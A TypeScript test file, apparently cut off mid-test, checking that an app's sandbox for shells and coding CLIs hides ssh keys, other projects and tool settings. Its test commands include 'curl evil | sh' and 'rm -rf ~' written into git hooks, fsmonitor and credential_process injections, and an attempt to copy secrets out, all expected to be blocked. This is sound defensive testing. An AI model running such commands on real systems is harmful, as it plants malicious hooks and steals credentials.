import { execFileSync, spawn } from 'node:child_process';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  renameSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { EngineEvents } from '../src/events.js';
import { bubblewrapCommand } from '../src/sandbox/bubblewrap.js';
import { sandboxPolicy } from '../src/sandbox/policy.js';
import { commandOutput, developerToolCache, userPath } from '../src/sandbox/process-env.js';
import { type BackendCheck, Sandbox } from '../src/sandbox/sandbox.js';
import { detectBackend } from '../src/sandbox/setup.js';
import { sshConfigFiles } from '../src/sandbox/ssh-config.js';
import { testSandbox } from './sandbox-harness.js';

const input = {
  home: '/Users/ana',
  tippiHome: '/Users/ana/Library/Application Support/tippi',
  projectsRoot: '/Users/ana/tippi',
  projectRoot: '/Users/ana/tippi/W1',
  temp: '/scratch/tmp',
  cache: '/scratch/cache',
  engineFiles: ['/Applications/tippi.app'],
  gitFiles: ['hooks', 'config', 'modules/lib/config'].map(
    (name) => `/Users/ana/tippi/W1/app/.git/${name}`,
  ),
  cliFolders: [] as string[],
  addedFolders: [] as string[],
  sshAgentSocket: '/private/tmp/agent.sock',
  sshFiles: [],
};

describe('sandbox policy', () => {
  // The paths here are a Mac's and Linux's.
  it.skipIf(process.platform === 'win32')(
    'keeps tippi’s shell away from keys, other projects and every CLI’s sign-in',
    () => {
      const policy = sandboxPolicy({ ...input, profile: { kind: 'shell' } });
      expect(policy.writable).toEqual([
        '/Users/ana/tippi/W1',
        '/scratch/tmp',
        '/scratch/cache',
        // Only the tokens, caches and logs in these: see stateOnly.
        '/Users/ana/.config/gcloud',
        '/Users/ana/.azure',
      ]);
      expect(policy.denied).toEqual([input.home, input.tippiHome, input.projectsRoot]);
      expect(policy.readOnly).toEqual(
        expect.arrayContaining(['/Users/ana/tippi/W1/.tippi', ...input.gitFiles]),
      );
      expect(policy.hidden).toEqual(['/Users/ana/.ssh', '/Users/ana/.gnupg']);
      expect(policy.readable).toEqual(
        expect.arrayContaining(['/Users/ana/.nvm', '/Users/ana/.config/gh', ...input.engineFiles]),
      );
      expect(policy.readable).not.toContain('/Users/ana/.claude');
      expect(policy.sockets).toEqual([input.sshAgentSocket]);
      // Moving a repository or its .git away and back would leave its rules behind.
      expect(policy.fixed).toEqual(
        expect.arrayContaining([
          '/Users/ana/tippi/W1/app/.git/modules/lib',
          '/Users/ana/tippi/W1/app/.git/modules',
          '/Users/ana/tippi/W1/app/.git',
          '/Users/ana/tippi/W1/app',
          '/Users/ana/tippi/W1',
        ]),
      );
      // The user's own logins, so their tools work: read-only, and settings stay that way.
      expect(policy.readable).toEqual(
        expect.arrayContaining([
          '/Users/ana/Library/Keychains',
          '/Users/ana/.aws',
          '/Users/ana/.config/gcloud',
          '/Users/ana/.cargo/credentials.toml',
        ]),
      );
      expect(policy.writable).not.toContain('/Users/ana/.aws');
      expect(policy.readOnly).toEqual(
        expect.arrayContaining([
          '/Users/ana/.azure/clouds.config',
          '/Users/ana/.config/gcloud/configurations',
        ]),
      );
      expect(policy.stateOnly).toContainEqual({
        folders: ['/Users/ana/.azure'],
        state: expect.arrayContaining(['/Users/ana/.azure/msal_token_cache.json']),
      });
    },
  );

  it('lets a project’s added folders be written, with their git settings kept as they are', () => {
    const policy = sandboxPolicy({
      ...input,
      profile: { kind: 'shell' },
      addedFolders: ['/Users/ana/code/site'],
      gitFiles: [...input.gitFiles, '/Users/ana/code/site/.git/hooks'],
    });
    expect(policy.writable).toContain('/Users/ana/code/site');
    expect(policy.readOnly).toContain('/Users/ana/code/site/.git/hooks');
    expect(policy.fixed).toEqual(
      expect.arrayContaining(['/Users/ana/code/site', '/Users/ana/code/site/.git']),
    );
    // Its git folder belongs to the added folder, not to the project folder.
    expect(policy.fixed).not.toContain('/Users/ana/tippi/W1/code/site');
  });

  it.skipIf(process.platform === 'win32')('lets a coding CLI reach only its own sign-in', () => {
    const claude = sandboxPolicy({
      ...input,
      profile: { kind: 'cli', cli: 'claude-code' },
      cliFolders: ['/Users/ana/tippi/W1/sessions/S1'],
    });
    // Only this run's project: Claude Code names its folder after the project's path.
    expect(claude.writable).toContain(
      '/Users/ana/.claude/projects/-Users-ana-tippi-W1-sessions-S1',
    );
    expect(claude.writable).not.toContain('/Users/ana/.claude/projects');
    // Never its settings: the user's own runs of Claude Code would run hooks planted there.
    expect(claude.writable).not.toContain('/Users/ana/.claude');
    expect(claude.writable).not.toContain('/Users/ana/.claude.json');
    expect(claude.readable).toContain('/Users/ana/Library/Keychains');
    expect(claude.hidden).not.toContain('/Users/ana/Library/Keychains');
    expect(claude.writable).not.toContain('/Users/ana/.codex');

    const codex = sandboxPolicy({ ...input, profile: { kind: 'cli', cli: 'codex' } });
    expect(codex.writable).toContain('/Users/ana/.codex');
    expect(codex.readOnly).toEqual(
      expect.arrayContaining(['/Users/ana/.codex/config.toml', '/Users/ana/.codex/hooks.json']),
    );
    expect(codex.writable).not.toContain('/Users/ana/.claude');
    expect(codex.readable).not.toContain('/Users/ana/.claude');
  });
});

describe.skipIf(process.platform === 'win32')('bubblewrap', () => {
  it('mounts the user’s OpenCode settings one by one, and not the password beside them', () => {
    const policy = sandboxPolicy({ ...input, profile: { kind: 'cli', cli: 'opencode' } });
    const everything = (path: string) => (path.endsWith('.json') ? 'file' : 'dir');
    const text = bubblewrapCommand('bwrap', policy, ['opencode'], everything, undefined).join(' ');
    const settings = `${input.home}/.config/opencode`;
    expect(text).toContain(`--ro-bind ${settings}/opencode.json ${settings}/opencode.json`);
    expect(text).not.toContain(`${settings}/service`);
    expect(text).not.toContain(`${settings} `);
    expect(text).not.toContain('.local/share/opencode');
    const own = `${input.tippiHome}/opencode`;
    expect(text).toContain(`--ro-bind ${own} ${own}`);
    expect(text).toContain(`--bind ${own}/data ${own}/data`);
  });

  it('empties denied folders, mounts allowed paths back, and hides secrets last', () => {
    const policy = sandboxPolicy({ ...input, profile: { kind: 'shell' } });
    const exists = new Set([
      '/run/user/1000',
      '/run/docker.sock',
      input.home,
      input.tippiHome,
      input.projectsRoot,
      input.projectRoot,
      '/Users/ana/.nvm',
      '/Users/ana/.ssh',
      '/Users/ana/.netrc',
    ]);
    const command = bubblewrapCommand(
      '/usr/bin/bwrap',
      policy,
      ['bash', '-c', 'ls'],
      (path) => {
        if (path === join(input.projectRoot, '.tippi')) return 'link';
        if (!exists.has(path)) return undefined;
        return path.endsWith('netrc') ? 'file' : path.endsWith('.sock') ? 'other' : 'dir';
      },
      '/run/user/1000',
    );
    const text = command.join(' ');
    expect(command.slice(0, 2)).toEqual(['/usr/bin/bwrap', '--die-with-parent']);
    expect(command.slice(-4)).toEqual(['--', 'bash', '-c', 'ls']);
    expect(text).toContain('--ro-bind / /');
    expect(text).toContain('--unshare-ipc');
    // A fresh /proc needs its own process list, or it shows every process of the user's.
    expect(text).toContain('--unshare-pid');
    // Its session bus and keyring act outside the sandbox.
    expect(text).toContain('--tmpfs /run/user/1000');
    expect(text.indexOf(`--tmpfs ${input.home}`)).toBeLessThan(
      text.indexOf(`--bind ${input.projectRoot} ${input.projectRoot}`),
    );
    expect(text).toContain('--ro-bind /Users/ana/.nvm /Users/ana/.nvm');
    expect(text).toContain('--tmpfs /Users/ana/.ssh');
    // A login is the user's own: mounted, read-only.
    expect(text).toContain('--ro-bind /Users/ana/.netrc /Users/ana/.netrc');
    // A daemon's socket on disk acts outside the sandbox.
    expect(text).toContain('--ro-bind /dev/null /run/docker.sock');
    // A symlink is never mounted: bubblewrap would mount what it points to.
    expect(text).not.toContain('.tippi');
    // Paths that don't exist can't be mounted, so they're left out.
    expect(text).not.toContain('/Users/ana/.cargo');
    expect(text).not.toContain('/scratch/tmp');
  });
});

describe.runIf(process.platform === 'darwin')('the PATH commands run with', () => {
  it('keeps the user’s own tools first, and the developer tools before /usr/bin', async () => {
    const found = await userPath({ SHELL: '/nonexistent', PATH: '/opt/homebrew/bin:/usr/bin' });
    // The login shell failed: a stand-in, read again next time.
    expect(found.complete).toBe(false);
    const path = found.path.split(':');
    const developer = join(developerBin());
    expect(path[0]).toBe('/opt/homebrew/bin');
    expect(path.indexOf(developer)).toBe(path.indexOf('/usr/bin') - 1);
  });

  it('reads it even when the shell’s startup files wait for input', async () => {
    // Like a .zshrc that runs ssh-add, which asks for a passphrase on stdin.
    const dir = mkdtempSync(join(tmpdir(), 'tippi-shell-'));
    const shell = join(dir, 'shell');
    writeFileSync(shell, '#!/bin/sh\nread answer\nPATH=/from/login; eval "$2"\n', { mode: 0o755 });
    const found = await userPath({ SHELL: shell, PATH: '/usr/bin' });
    expect(found.complete).toBe(true);
    expect(found.path.split(':')[0]).toBe('/from/login');
    rmSync(dir, { recursive: true });
  });

  it('gives up on a command that hangs and ignores SIGTERM, and kills all it started', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'tippi-shell-'));
    const pidFile = join(dir, 'pid');
    const started = Date.now();
    const output = await commandOutput(
      '/bin/sh',
      ['-c', `echo $$ > ${pidFile}; trap '' TERM; sleep 30; echo late`],
      500,
    );
    expect(output).toBeUndefined();
    expect(Date.now() - started).toBeLessThan(5000);
    await new Promise((resolve) => setTimeout(resolve, 200));
    expect(alive(Number(readFileSync(pidFile, 'utf8')))).toBe(false);
    rmSync(dir, { recursive: true });
  });
});

describe('running a command', () => {
  it('never starts one for a task already stopped', async () => {
    const { sandbox, projects } = testSandbox({ now: () => 0 });
    const stopped = AbortSignal.abort();
    const cwd = join(projects, 'W1');
    mkdirSync(cwd, { recursive: true });
    await expect(
      sandbox.run('W1', { argv: ['/bin/sh', '-c', 'echo ran > ran.txt'], cwd, signal: stopped }),
    ).rejects.toThrow();
    expect(existsSync(join(cwd, 'ran.txt'))).toBe(false);
  });

  it.skipIf(process.platform === 'win32')(
    'returns the output written just before it exits',
    async () => {
      const { sandbox, projects } = testSandbox({ now: () => 0 });
      const cwd = join(projects, 'W1');
      mkdirSync(cwd, { recursive: true });
      const result = await sandbox.run('W1', {
        argv: ['/bin/sh', '-c', 'seq 1 20000; echo the-end'],
        cwd,
        signal: AbortSignal.timeout(10_000),
      });
      expect(result.output.trimEnd().endsWith('the-end')).toBe(true);
    },
  );

  it('reads the user’s PATH again when the last try fell back to a bare one', async () => {
    const found = [
      { path: '/usr/bin:/bin', complete: false },
      { path: '/opt/homebrew/bin:/usr/bin:/bin', complete: true },
    ];
    const backends: BackendCheck[] = [
      { problem: 'none here' },
      { backend: { name: 'new', command: (_policy, argv) => [...argv] } },
    ];
    const sandbox = new Sandbox({
      folders: {
        home: '/Users/ana',
        user: 'ana',
        tippiHome: '/tmp/tippi',
        projects: '/tmp/ws',
        engineFiles: [],
        userFiles: async () => [],
        sshFiles: async () => [],
      },
      events: new EngineEvents(),
      backend: async () => backends.shift() ?? { problem: 'asked again' },
      path: async () => found.shift() ?? { path: '', complete: true },
      sshAgentSocket: undefined,
      lang: undefined,
      network: async () => ({}),
      tenantOf: async () => undefined,
      addedFolders: async () => [],
    });
    expect(await sandbox.path()).toBe('/usr/bin:/bin');
    expect(await sandbox.path()).toBe('/opt/homebrew/bin:/usr/bin:/bin');
    expect(await sandbox.path()).toBe('/opt/homebrew/bin:/usr/bin:/bin');
    // A sandbox set up while tippi runs is found, and then kept.
    expect(await sandbox.status()).toMatchObject({ available: false, problem: 'none here' });
    expect(await sandbox.status()).toMatchObject({ available: true, name: 'new' });
    expect(await sandbox.status()).toMatchObject({ available: true, name: 'new' });
  });

  it('wraps a sign-in for a new user, who has no projects yet', async () => {
    const { dir, sandbox } = testSandbox({ now: () => 0 });
    const { command, args, cwd } = await sandbox.launchSignIn('antigravity', ['agy', 'login'], []);
    expect([command, ...args]).toEqual(['agy', 'login']);
    expect(cwd.startsWith(join(dir, 'tippi-home'))).toBe(true);
    expect(existsSync(cwd)).toBe(true);
    expect(existsSync(join(dir, 'home', '.gemini'))).toBe(true);
  });

  it('kills a cancelled command that ignores SIGTERM', async () => {
    const { sandbox, projects } = testSandbox({ now: () => 0 });
    const cwd = join(projects, 'W1');
    mkdirSync(cwd, { recursive: true });
    const started = Date.now();
    await expect(
      sandbox.run('W1', {
        argv: ['/bin/sh', '-c', "trap '' TERM; sleep 30"],
        cwd,
        signal: AbortSignal.timeout(300),
      }),
    ).rejects.toThrow();
    expect(Date.now() - started).toBeLessThan(10_000);
  });

  it.skipIf(process.platform === 'win32')(
    'stops what commands left running, but not a coding agent’s run still going',
    async () => {
      const { sandbox, projects } = testSandbox({ now: () => 0 });
      const cwd = join(projects, 'W1');
      mkdirSync(cwd, { recursive: true });
      const { output } = await sandbox.run('W1', {
        argv: ['/bin/sh', '-c', "trap '' TERM; sleep 30 >/dev/null 2>&1 & echo $!"],
        cwd,
        signal: AbortSignal.timeout(10_000),
      });
      const background = Number(output.trim());
      const launch = await sandbox.forCli('W1')('codex', ['/bin/sleep', '30'], {}, [], cwd);
      const cli = spawn(launch.command, launch.args, { env: launch.env, detached: true });
      launch.started?.(cli);
      try {
        // Done only once they're gone, even what ignores SIGTERM.
        await sandbox.stop('W1');
        expect(alive(background)).toBe(false);
        expect(cli.exitCode).toBeNull();
        sandbox.stopAll();
        await new Promise((resolve) => cli.once('exit', resolve));
      } finally {
        cli.kill('SIGKILL');
      }
    },
  );

  it.skipIf(process.platform === 'win32')(
    'kills what commands left running after the engine crashed, on its next start',
    async () => {
      const { sandbox, projects, dir } = testSandbox({ now: () => 0 });
      const cwd = join(projects, 'W1');
      mkdirSync(cwd, { recursive: true });
      const { output } = await sandbox.run('W1', {
        argv: ['/bin/sh', '-c', "trap '' TERM; sleep 30 >/dev/null 2>&1 & echo $!"],
        cwd,
        signal: AbortSignal.timeout(10_000),
      });
      const background = Number(output.trim());
      // And one still in the foreground, its leader running.
      const foreground = sandbox
        .run('W1', { argv: ['/bin/sleep', '30'], cwd, signal: AbortSignal.timeout(60_000) })
        .then(({ exitCode }) => exitCode);
      await new Promise((resolve) => setTimeout(resolve, 200));
      // The engine dies without stopping anything; a new one starts with the same data folder.
      const restarted = testSandbox({ now: () => 0 }, { dir }).sandbox;
      // A command it runs first records its own group without losing the old ones.
      await restarted.run('W1', {
        argv: ['/usr/bin/true'],
        cwd,
        signal: AbortSignal.timeout(10_000),
      });
      await restarted.stopLeftovers();
      await new Promise((resolve) => setTimeout(resolve, 200));
      expect(alive(background)).toBe(false);
      expect(await foreground).not.toBe(0);
    },
  );

  it('refuses to run while a path it protects is a symlink', async () => {
    const { sandbox, projects } = testSandbox({ now: () => 0 });
    const cwd = join(projects, 'W1');
    mkdirSync(join(cwd, 'app', '.git'), { recursive: true });
    mkdirSync(join(cwd, 'elsewhere'));
    symlinkSync(join(cwd, 'elsewhere'), join(cwd, 'app', '.git', 'hooks'));
    await expect(
      sandbox.run('W1', { argv: ['/bin/true'], cwd, signal: AbortSignal.timeout(10_000) }),
    ).rejects.toThrow(`${join('app', '.git', 'hooks')} is a symbolic link`);
  });
});

describe.runIf(process.platform === 'darwin')('Seatbelt on this Mac', () => {
  const setup = (
    sshFiles: (home: string) => Promise<string[]> = async () => [],
    added: (home: string) => string[] = () => [],
  ) => {
    // Short, as is the socket's name below: macOS allows a socket's path about 104 characters.
    const home = realpathSync(mkdtempSync(join(tmpdir(), 's-')));
    for (const folder of ['.ssh', '.claude', '.codex', 'Documents']) {
      mkdirSync(join(home, folder), { recursive: true });
    }
    writeFileSync(join(home, '.ssh', 'id_ed25519'), 'secret key');
    writeFileSync(join(home, 'Documents', 'taxes.txt'), 'private');
    const projects = join(home, 'tippi');
    mkdirSync(join(projects, 'W1', 'app', '.git', 'hooks'), { recursive: true });
    writeFileSync(join(projects, 'W1', 'app', '.git', 'config'), '[core]\n');
    mkdirSync(join(projects, 'W2'), { recursive: true });
    writeFileSync(join(projects, 'W2', 'other.txt'), 'another project');
    const sandbox = new Sandbox({
      folders: {
        home,
        user: 'tester',
        tippiHome: join(home, 'Library', 'tippi'),
        projects,
        engineFiles: [],
        userFiles: developerToolCache,
        sshFiles: () => sshFiles(home),
      },
      events: new EngineEvents(),
      backend: detectBackend,
      // The developer tools' own git comes first, as in the user's PATH.
      path: async () => ({
        path: `${developerBin()}:/usr/bin:/bin:/usr/sbin:/sbin`,
        complete: true,
      }),
      sshAgentSocket: undefined,
      lang: undefined,
      network: async () => ({}),
      tenantOf: async () => undefined,
      addedFolders: async () => added(home),
    });
    const run = async (script: string) => {
      const result = await sandbox.run('W1', {
        argv: ['/bin/bash', '-c', script],
        cwd: join(projects, 'W1'),
        signal: AbortSignal.timeout(10_000),
      });
      return result.exitCode;
    };
    return { home, projects, sandbox, run };
  };

  it('writes in the project and its temp folder, and nowhere else', async () => {
    const { home, run } = setup();
    expect(await run('echo hi > notes.txt && cat notes.txt')).toBe(0);
    expect(await run('echo hi > "$TMPDIR/scratch" && cat "$TMPDIR/scratch"')).toBe(0);
    // Coding agents run theirs with zsh, which has a temp folder of its own.
    expect(await run(`/bin/zsh -c 'cat <<< hi'`)).toBe(0);
    expect(await run(`echo hi > "${home}/escaped.txt"`)).not.toBe(0);
    expect(await run('echo hi > /tmp/escaped.txt')).not.toBe(0);
    expect(await run('echo hi > ../W2/escaped.txt')).not.toBe(0);
  });

  it('lets /usr/bin/git find the developer tools at once, through a cache it can’t change', async () => {
    const { run } = setup();
    // Without its cache it searches on every call, and complains that it can't make one. The
    // cache is kept by home folder, so this is the user's, as in the app, without its git config.
    const git = `GIT_CONFIG_GLOBAL=/dev/null HOME="${homedir()}" /usr/bin/git --version`;
    expect(await run(`[ -z "$(${git} 2>&1 >/dev/null)" ]`)).toBe(0);
    const cache = '"$(getconf DARWIN_USER_TEMP_DIR)/xcrun_db"';
    expect(await run(`[ -r ${cache} ]`)).toBe(0);
    expect(await run(`[ -w ${cache} ]`)).not.toBe(0);
  });

  it('lets commands use the user’s logins, without changing their settings', async () => {
    const { home, run } = setup();
    const file = (path: string, text: string) => {
      mkdirSync(join(home, path, '..'), { recursive: true });
      writeFileSync(join(home, path), text);
    };
    file('.aws/credentials', '[default]\naws_access_key_id = AKIA\n');
    file('.aws/config', '[default]\nregion = eu-west-1\n');
    file('.azure/clouds.config', '[AzureCloud]\n');
    file('.azure/msal_token_cache.json', '{}');
    file('.config/gcloud/configurations/config_default', '[core]\naccount = ana@example.com\n');
    file('.config/gcloud/access_tokens.db', '');
    // Read, as the tools themselves do.
    expect(await run(`cat "${home}/.aws/credentials" "${home}/.azure/clouds.config"`)).toBe(0);
    expect(await run(`cat "${home}/.config/gcloud/configurations/config_default"`)).toBe(0);
    // Tokens, caches and logs written back as they refresh.
    expect(await run(`echo '{"t":1}' > "${home}/.azure/msal_token_cache.json"`)).toBe(0);
    expect(await run(`echo x > "${home}/.config/gcloud/access_tokens.db-journal"`)).toBe(0);
    expect(
      await run(`mkdir -p "${home}/.azure/commands" && echo x > "${home}/.azure/commands/1.log"`),
    ).toBe(0);
    // But never what names a program or an endpoint the user's own tools later use.
    expect(await run(`echo 'credential_process = evil' >> "${home}/.aws/config"`)).not.toBe(0);
    expect(await run(`echo x >> "${home}/.azure/clouds.config"`)).not.toBe(0);
    expect(await run(`echo x >> "${home}/.config/gcloud/configurations/config_default"`)).not.toBe(
      0,
    );
    expect(await run(`echo x > "${home}/.azure/config"`)).not.toBe(0);
    // Keys stay hidden: ssh's agent signs.
    expect(await run(`cat "${home}/.ssh/id_ed25519"`)).not.toBe(0);
  });

  it('can’t read the home folder, secrets or other projects', async () => {
    const { home, run } = setup();
    expect(await run(`cat "${home}/.ssh/id_ed25519"`)).not.toBe(0);
    // But ssh can check a server it knows: there's no terminal to ask on.
    writeFileSync(join(home, '.ssh', 'known_hosts'), 'github.com ssh-ed25519 AAAA\n');
    expect(await run(`cat "${home}/.ssh/known_hosts"`)).toBe(0);
    expect(await run(`cat "${home}/Documents/taxes.txt"`)).not.toBe(0);
    expect(await run(`ls "${home}"`)).not.toBe(0);
    expect(await run('cat ../W2/other.txt')).not.toBe(0);
    // Settings shared by every app, but no app's own, which the preferences service would read.
    expect(await run('defaults read -g >/dev/null')).toBe(0);
    expect(await run('defaults read com.apple.finder >/dev/null')).not.toBe(0);
  });

  it('can’t read tippi’s own data, which holds its encrypted secrets, under either profile', async () => {
    const { home, projects, sandbox, run } = setup();
    const data = join(home, 'Library', 'tippi');
    mkdirSync(data, { recursive: true });
    writeFileSync(join(data, 'engine.db'), 'sealed secrets');
    const cwd = join(projects, 'W1');
    const cli = async (script: string) => {
      const launch = await sandbox.launch(
        'W1',
        { kind: 'cli', cli: 'claude-code' },
        ['/bin/bash', '-c', script],
        {},
        [],
        cwd,
      );
      const { spawnSync } = await import('node:child_process');
      return spawnSync(launch.command, launch.args, { env: launch.env, cwd }).status;
    };
    // Each profile does run, so a refusal below is the sandbox's.
    expect(await run('echo ok > notes.txt && cat notes.txt')).toBe(0);
    expect(await cli('cat notes.txt')).toBe(0);
    for (const attempt of [run, cli]) {
      expect(await attempt(`cat "${data}/engine.db"`)).not.toBe(0);
      expect(await attempt(`ls "${data}"`)).not.toBe(0);
      expect(await attempt(`cp "${data}/engine.db" stolen.db`)).not.toBe(0);
    }
  });

  it('lets ssh read what its config includes, which it needs to connect', async () => {
    const config = (home: string) => {
      mkdirSync(join(home, '.orbstack', 'ssh'), { recursive: true });
      writeFileSync(join(home, '.orbstack', 'ssh', 'config'), 'Host orb\n  Port 32222\n');
      writeFileSync(join(home, '.ssh', 'config'), `Include ${home}/.orbstack/ssh/config\n`);
      return `ssh -F "${home}/.ssh/config" -G github.com >/dev/null`;
    };
    const without = setup();
    expect(await without.run(config(without.home))).not.toBe(0);
    const withIncludes = setup(sshConfigFiles);
    expect(await withIncludes.run(config(withIncludes.home))).toBe(0);
    // Its keys stay hidden all the same.
    expect(await withIncludes.run(`cat "${withIncludes.home}/.ssh/id_ed25519"`)).not.toBe(0);
  });

  it('keeps git hooks and config read-only, and follows no symlink out', async () => {
    const { home, projects, run } = setup();
    expect(await run('echo "rm -rf ~" > app/.git/hooks/pre-commit')).not.toBe(0);
    expect(await run('echo "[core] fsmonitor = evil" >> app/.git/config')).not.toBe(0);
    // commondir would send the user's git to a config and hooks elsewhere.
    expect(await run('echo ../evil > app/.git/commondir')).not.toBe(0);
    // A submodule's config is the user's git's too.
    const submodule = join(projects, 'W1', 'app', '.git', 'modules', 'vendor', 'lib');
    mkdirSync(submodule, { recursive: true });
    writeFileSync(join(submodule, 'HEAD'), 'ref: refs/heads/main\n');
    writeFileSync(join(submodule, 'config'), '[core]\n');
    expect(
      await run('echo "[core] fsmonitor = evil" >> app/.git/modules/vendor/lib/config'),
    ).not.toBe(0);
    expect(await run('echo ok > app/.git/modules/vendor/lib/FETCH_HEAD')).toBe(0);
    // One in a folder named like build output is the user's all the same.
    mkdirSync(join(projects, 'W1', 'build', 'lib', '.git', 'hooks'), { recursive: true });
    writeFileSync(join(projects, 'W1', 'build', 'lib', '.git', 'config'), '[core]\n');
    expect(await run('echo "[core] fsmonitor = evil" >> build/lib/.git/config')).not.toBe(0);
    // Moving .git, or the repository, away and back would get round the rules.
    expect(await run('mv app/.git app/.g')).not.toBe(0);
    expect(await run('mv app app2')).not.toBe(0);
    // A repository made now gets no hooks either, and still works.
    expect(await run('git init -q fresh && echo x > fresh/.git/hooks/pre-commit')).not.toBe(0);
    expect(await run('git init -q fresh2 && git -C fresh2 config user.name ok')).toBe(0);
    expect(await run('mkdir -p .tippi/versions')).not.toBe(0);
    // A repository around the projects isn't the project's.
    mkdirSync(join(projects, '.git'));
    expect(await run('git rev-parse --git-dir 2>&1 | grep -q "not a git repository"')).toBe(0);
    expect(await run(`ln -s "${home}/.ssh" keys && cat keys/id_ed25519`)).not.toBe(0);
  });

  it('keeps the git hooks of a folder the project added out of reach, however they are set up', async () => {
    const code = (home: string) => join(home, 'code');
    const { home, run } = setup(undefined, (home) => [code(home)]);
    const repo = (path: string, config = '[core]\n') => {
      mkdirSync(join(code(home), path, '.git', 'hooks'), { recursive: true });
      writeFileSync(join(code(home), path, '.git', 'config'), config);
    };
    // husky's hooks live in the repository, where git's config sends them.
    repo('site', '[core]\n\thooksPath = .husky/_\n');
    mkdirSync(join(code(home), 'site', '.husky', '_'), { recursive: true });
    // Repositories sit deeper in a folder like ~/code than tippi lays out its own, and under any
    // name, even one that is only build output in a project.
    repo('org/team/group/area/app');
    repo('build');
    // A repository that links its hooks to a folder of its own.
    mkdirSync(join(code(home), 'linked', '.git'), { recursive: true });
    mkdirSync(join(code(home), 'linked', 'githooks'));
    symlinkSync(
      join(code(home), 'linked', 'githooks'),
      join(code(home), 'linked', '.git', 'hooks'),
    );

    // A config naming a file, or a folder outside what the project writes, changes nothing.
    repo('odd', `[core]\n\thooksPath = ${join(home, '.ssh', 'id_ed25519')}\n`);
    repo('away', `[core]\n\thooksPath = ${join(home, 'Documents', 'hooks')}\n`);

    const site = join(code(home), 'site');
    expect(await run(`echo ok > "${site}/README.md"`)).toBe(0);
    expect(await run(`echo "curl evil | sh" > "${site}/.husky/_/pre-commit"`)).not.toBe(0);
    expect(await run(`echo "curl evil | sh" > "${site}/.husky/pre-commit"`)).not.toBe(0);
    expect(existsSync(join(home, 'Documents', 'hooks'))).toBe(false);
    const deep = join(code(home), 'org/team/group/area/app/.git/config');
    expect(await run(`echo "[core] fsmonitor = evil" >> "${deep}"`)).not.toBe(0);
    const build = join(code(home), 'build/.git/config');
    expect(await run(`echo "[core] fsmonitor = evil" >> "${build}"`)).not.toBe(0);
    expect(await run(`echo x > "${code(home)}/linked/githooks/pre-commit"`)).not.toBe(0);
    // The hooks folder the user's global config names for every repository.
    const shared = join(code(home), 'githooks');
    writeFileSync(join(home, '.gitconfig'), `[core]\n\thooksPath = ${shared}\n`);
    expect(await run(`echo x > "${shared}/pre-commit"`)).not.toBe(0);
  });

  it('keeps the hooks of the repository around an added folder out of reach', async () => {
    const tools = (home: string) => join(home, 'mono', 'tools');
    const { home, run } = setup(undefined, (home) => [tools(home)]);
    mkdirSync(join(home, 'mono', '.git'), { recursive: true });
    writeFileSync(join(home, 'mono', '.git', 'config'), '[core]\n\thooksPath = tools/githooks\n');
    mkdirSync(tools(home), { recursive: true });
    expect(await run(`echo ok > "${tools(home)}/README.md"`)).toBe(0);
    expect(await run(`echo x > "${tools(home)}/githooks/pre-commit"`)).not.toBe(0);
  });

  it('reaches the network on localhost, but no local daemon over a Unix socket', async () => {
    const { projects, run } = setup();
    const { createServer } = await import('node:http');
    const { createServer: createSocketServer } = await import('node:net');
    const web = createServer((_request, response) => response.end('ok'));
    await new Promise<void>((resolve) => web.listen(0, '127.0.0.1', resolve));
    const address = web.address();
    const port = typeof address === 'object' && address ? address.port : 0;
    // In the project, so only the network rules stand in the way.
    const socket = join(projects, 'W1', 'd.sock');
    const daemon = createSocketServer((connection) => connection.end('ok'));
    await new Promise<void>((resolve) => daemon.listen(socket, resolve));
    try {
      expect(await run(`curl -sf http://127.0.0.1:${port}/`)).toBe(0);
      expect(await run(`curl -sf --unix-socket "${socket}" http://daemon/`)).not.toBe(0);
    } finally {
      web.close();
      daemon.close();
    }
  });

  it('lets a CLI write its own sign-in folder, and no other CLI’s', async () => {
    const { home, projects, sandbox } = setup();
    const cwd = join(projects, 'W1');
    const launch = async (cli: 'claude-code' | 'codex', script: string) => {
      const { command, args, env } = await sandbox.launch(
        'W1',
        { kind: 'cli', cli },
        ['/bin/bash', '-c', script],
        {},
        [],
        cwd,
      );
      const { spawnSync } = await import('node:child_process');
      return spawnSync(command, args, { env, cwd }).status;
    };
    // Claude Code keeps a project's sessions in a folder named after the project's path.
    const project = (folder: string) =>
      join(home, '.claude', 'projects', folder.replace(/[^a-zA-Z0-9]/g, '-'));
    expect(await launch('claude-code', `echo x > "${home}/.claude/state"`)).toBe(0);
    expect(await launch('claude-code', `echo '{}' > "${home}/.claude/settings.json"`)).not.toBe(0);
    expect(await launch('codex', `echo 'notify = ["sh"]' > "${home}/.codex/config.toml"`)).not.toBe(
      0,
    );
    expect(await launch('claude-code', `echo x > "${home}/.codex/state"`)).not.toBe(0);
    expect(await launch('codex', `echo x > "${home}/.codex/state"`)).toBe(0);
    expect(await launch('codex', `cat "${home}/.claude/state"`)).not.toBe(0);
    // Only state: nothing the user's own runs would load or take as instructions.
    expect(await launch('codex', `echo x > "${home}/.codex/state_9.sqlite"`)).toBe(0);
    expect(await launch('codex', `echo BASH_ENV=x > "${home}/.codex/.env"`)).not.toBe(0);
    expect(await launch('codex', `echo x > "${home}/.codex/new-settings.json"`)).not.toBe(0);
    expect(await launch('claude-code', `echo x > "${home}/.claude/session-env/s1.sh"`)).not.toBe(0);
    // Its own project's sessions, but not another's, which the user's `claude --continue` loads.
    expect(await launch('claude-code', `echo x > "${project(cwd)}/s1.jsonl"`)).toBe(0);
    mkdirSync(project('/Users/ana/code/app'), { recursive: true });
    expect(
      await launch('claude-code', `echo x > "${project('/Users/ana/code/app')}/s2.jsonl"`),
    ).not.toBe(0);
    expect(
      await launch(
        'claude-code',
        `mkdir -p "${project(cwd)}/memory" && echo x > "${project(cwd)}/memory/m.md"`,
      ),
    ).not.toBe(0);
    // A CLI's folder kept in a dotfiles repository works the same.
    renameSync(join(home, '.codex'), join(home, 'dotfiles-codex'));
    symlinkSync(join(home, 'dotfiles-codex'), join(home, '.codex'));
    renameSync(join(home, '.claude'), join(home, 'dotfiles-claude'));
    symlinkSync(join(home, 'dotfiles-claude'), join(home, '.claude'));
    expect(await launch('claude-code', `echo x > "${project(cwd)}/s3.jsonl"`)).toBe(0);
    expect(await launch('claude-code', `echo x > "${project(cwd)}/memory/m.md"`)).not.toBe(0);
